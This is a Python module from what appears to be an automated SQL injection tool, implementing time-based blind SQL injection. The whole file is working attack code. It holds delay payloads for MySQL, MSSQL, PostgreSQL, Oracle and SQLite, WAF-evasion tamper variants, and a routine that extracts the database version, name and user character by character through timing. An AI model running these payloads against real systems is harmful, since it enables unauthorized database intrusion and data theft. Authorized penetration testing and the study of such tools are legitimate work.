"""
Technique: Time-Based Blind SQLi
----------------------------------
When no visual difference exists between true/false responses,
we use deliberate time delays to confirm injection.

Techniques per DB:
  MySQL      : SLEEP(N), BENCHMARK(N,MD5(1))
  MSSQL      : WAITFOR DELAY '0:0:N'
  PostgreSQL : pg_sleep(N)
  Oracle     : dbms_pipe.receive_message('x',N), UTL_HTTP (OOB)
  SQLite     : randomblob(N*1000000)  (CPU burn)
  Generic    : Heavy query stacking

Adaptive timing:
  - Measures baseline response time first
  - Uses 3x baseline as threshold (not hardcoded 5s)
  - Retries to eliminate false positives
  - Tracks jitter/variance across multiple requests
"""

import time
import statistics
from ..core import request, R, G, Y, C, DIM, BOLD, RST
from ..tamper.engine import generate_variants


# Time-delay payloads per DB
TIME_PAYLOADS = {
    "MySQL": [
        ("sleep",        "' AND SLEEP({delay})--",                           True),
        ("sleep_or",     "' OR SLEEP({delay})--",                            True),
        ("benchmark",    "' AND BENCHMARK({bench},MD5(1))--",                True),
        ("sleep_if",     "' AND IF(1=1,SLEEP({delay}),0)--",                 True),
        ("sleep_case",   "' AND (CASE WHEN 1=1 THEN SLEEP({delay}) ELSE 0 END)--", True),
        ("sleep_int",    " AND SLEEP({delay})--",                            False),
    ],
    "MSSQL": [
        ("waitfor",      "'; WAITFOR DELAY '0:0:{delay}'--",                 True),
        ("waitfor_and",  "' AND 1=1; WAITFOR DELAY '0:0:{delay}'--",        True),
        ("waitfor_int",  " WAITFOR DELAY '0:0:{delay}'--",                  False),
    ],
    "PostgreSQL": [
        ("pg_sleep",     "' AND (SELECT 1 FROM pg_sleep({delay}))=1--",      True),
        ("pg_sleep_or",  "' OR (SELECT 1 FROM pg_sleep({delay}))=1--",       True),
        ("pg_sleep_int", " AND (SELECT 1 FROM pg_sleep({delay}))=1--",       False),
    ],
    "Oracle": [
        ("dbms_pipe",    "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE(CHR(65)||CHR(65)||CHR(65),{delay})--", True),
        ("heavy_query",  "' AND 1=(SELECT COUNT(*) FROM all_objects,all_objects,all_objects WHERE ROWNUM<100000)--", True),
    ],
    "SQLite": [
        ("randomblob",   "' AND 1=(SELECT 1 FROM (SELECT randomblob({blob})) LIMIT 1)--", True),
    ],
    "generic": [
        ("sleep",        "' AND SLEEP({delay})--",                           True),
        ("waitfor",      "'; WAITFOR DELAY '0:0:{delay}'--",                 True),
        ("pg_sleep",     "' AND (SELECT 1 FROM pg_sleep({delay}))=1--",      True),
        ("benchmark",    "' AND BENCHMARK({bench},MD5(1))--",                True),
    ],
}

# Conditional time payloads for data extraction (extract char by char via timing)
CONDITIONAL_TIME = {
    "MySQL":      "' AND IF(ASCII(SUBSTRING(({query}),{pos},1))>{val},SLEEP({delay}),0)--",
    "MSSQL":      "'; IF ASCII(SUBSTRING(({query}),{pos},1))>{val} WAITFOR DELAY '0:0:{delay}'--",
    "PostgreSQL":  "' AND (SELECT CASE WHEN ASCII(SUBSTRING(({query}),{pos},1))>{val} THEN pg_sleep({delay}) ELSE pg_sleep(0) END)=1--",
    "SQLite":     "' AND (CASE WHEN ASCII(SUBSTR(({query}),{pos},1))>{val} THEN randomblob(200000000) ELSE 0 END)=0--",
}

EXTRACTION_QUERIES_TIME = {
    "MySQL":      {"version": "SELECT VERSION()", "database": "SELECT DATABASE()", "user": "SELECT USER()"},
    "PostgreSQL": {"version": "SELECT version()", "database": "SELECT current_database()", "user": "SELECT current_user"},
    "MSSQL":      {"version": "SELECT @@VERSION", "database": "SELECT DB_NAME()", "user": "SELECT SYSTEM_USER"},
    "SQLite":     {"version": "SELECT sqlite_version()"},
    "generic":    {"version": "SELECT VERSION()", "database": "SELECT DATABASE()"},
}


def _measure_baseline(url: str, param: str, method: str,
                       cookies: str, samples: int = 3) -> tuple:
    """
    Measure stable baseline response time.
    Returns (mean, stdev, max_observed).
    """
    times = []
    for _ in range(samples):
        resp = request(url, params={param: "1"} if method.upper() == "GET" else None,
                       data={param: "1"} if method.upper() != "GET" else None,
                       method=method, cookies=cookies)
        if resp["elapsed"] > 0:
            times.append(resp["elapsed"])
        time.sleep(0.2)

    if not times:
        return (1.0, 0.5, 2.0)

    mean = statistics.mean(times)
    stdev = statistics.stdev(times) if len(times) > 1 else 0.3
    return (round(mean, 3), round(stdev, 3), round(max(times), 3))


def _send_timed(url: str, param: str, payload: str,
                method: str, cookies: str) -> float:
    """Send payload and return elapsed time."""
    if method.upper() == "GET":
        resp = request(url, params={param: payload}, cookies=cookies)
    else:
        resp = request(url, method=method, data={param: payload}, cookies=cookies)
    return resp["elapsed"]


def _confirm_delay(url: str, param: str, payload: str, method: str,
                    cookies: str, expected_delay: float, threshold: float,
                    retries: int = 2) -> bool:
    """
    Confirm a time-based hit with multiple retries to eliminate false positives.
    """
    hits = 0
    for _ in range(retries):
        elapsed = _send_timed(url, param, payload, method, cookies)
        if elapsed >= threshold:
            hits += 1
        time.sleep(0.3)
    return hits >= (retries // 2 + 1)  # majority confirm


def run(url: str, param: str, baseline: dict,
        method: str = "GET", cookies: str = None,
        db_hint: str = None, waf_name: str = None,
        tamper: bool = False, extract: bool = True,
        delay: int = 5, verbose: bool = True) -> dict:

    results = {
        "technique": "time_based",
        "vulnerable": False,
        "inject_payload": None,
        "db_engine": db_hint,
        "extracted_data": {},
        "baseline_time": 0,
        "triggered_time": 0,
        "requests_made": 0,
    }

    if verbose:
        print(f"\n  {C}[TIME-BASED]{RST} Measuring baseline timing...")

    mean_t, stdev_t, max_t = _measure_baseline(url, param, method, cookies)
    threshold = max(mean_t + delay * 0.8, mean_t * 3)
    results["baseline_time"] = mean_t
    results["requests_made"] += 3

    if verbose:
        print(f"  {DIM}    Baseline: {mean_t}s ± {stdev_t}s | "
              f"Trigger threshold: {threshold:.1f}s{RST}")

    # DB order: try hinted DB first, then generic
    db_order = [db_hint, "generic"] if db_hint else ["generic", "MySQL", "MSSQL", "PostgreSQL"]
    bench_n = 5000000

    for db_try in db_order:
        if not db_try:
            continue
        payloads = TIME_PAYLOADS.get(db_try, TIME_PAYLOADS["generic"])

        for name, tmpl, needs_quotes in payloads:
            payload = tmpl.format(delay=delay, bench=bench_n, blob=200000000)

            variants = generate_variants(payload, waf_name) if tamper else [("raw", payload)]

            for vname, final_payload in variants[:2]:
                results["requests_made"] += 1
                elapsed = _send_timed(url, param, final_payload, method, cookies)

                if verbose:
                    marker = f"{G}[{elapsed:.2f}s]{RST}" if elapsed >= threshold else f"{DIM}[{elapsed:.2f}s]{RST}"
                    print(f"  {marker} {name} ({vname})", end="\r")

                if elapsed >= threshold:
                    # Confirm with retries
                    confirmed = _confirm_delay(url, param, final_payload,
                                               method, cookies, delay, threshold)
                    results["requests_made"] += 2

                    if confirmed:
                        results["vulnerable"] = True
                        results["inject_payload"] = final_payload
                        results["triggered_time"] = elapsed
                        results["db_engine"] = db_try if db_try != "generic" else db_hint

                        if verbose:
                            print()
                            print(f"\n  {R}{BOLD}[!!!] TIME-BASED BLIND CONFIRMED{RST}")
                            print(f"        DB guess  : {db_try}")
                            print(f"        Payload   : {final_payload[:80]}")
                            print(f"        Elapsed   : {elapsed:.3f}s (threshold: {threshold:.1f}s)")
                            print(f"        Tamper    : {vname}")

                        if extract and db_try in CONDITIONAL_TIME:
                            _extract_via_timing(
                                url, param, final_payload, results,
                                db_try, method, cookies, delay, threshold, verbose
                            )

                        return results

    if verbose:
        print(f"\n  {DIM}[-] Time-based: not vulnerable{RST}")

    return results


def _extract_via_timing(url, param, working_payload, results,
                         db, method, cookies, delay, threshold, verbose):
    """Extract data using conditional time delays."""
    if db not in CONDITIONAL_TIME:
        return

    template = CONDITIONAL_TIME[db]
    queries = EXTRACTION_QUERIES_TIME.get(db, EXTRACTION_QUERIES_TIME["generic"])

    if verbose:
        print(f"\n  {C}[*] Extracting data via timing (~{delay}s per true bit)...{RST}")

    short_delay = min(2, delay)

    for data_type, query in list(queries.items())[:2]:
        if verbose:
            print(f"  [~] {data_type}...", end=" ", flush=True)

        extracted = ""
        for pos in range(1, 24):
            lo, hi = 32, 126
            while lo < hi:
                mid = (lo + hi) // 2
                cond_payload = template.format(
                    query=query, pos=pos, val=mid, delay=short_delay
                )
                elapsed = _send_timed(url, param, cond_payload, method, cookies)
                results["requests_made"] += 1

                if elapsed >= (short_delay * 0.8):
                    lo = mid + 1
                else:
                    hi = mid

            char = chr(lo) if 32 <= lo <= 126 else None
            if not char or ord(char) < 33:
                break
            extracted += char

        results["extracted_data"][data_type] = extracted
        if verbose:
            print(f"{G}{extracted}{RST}")
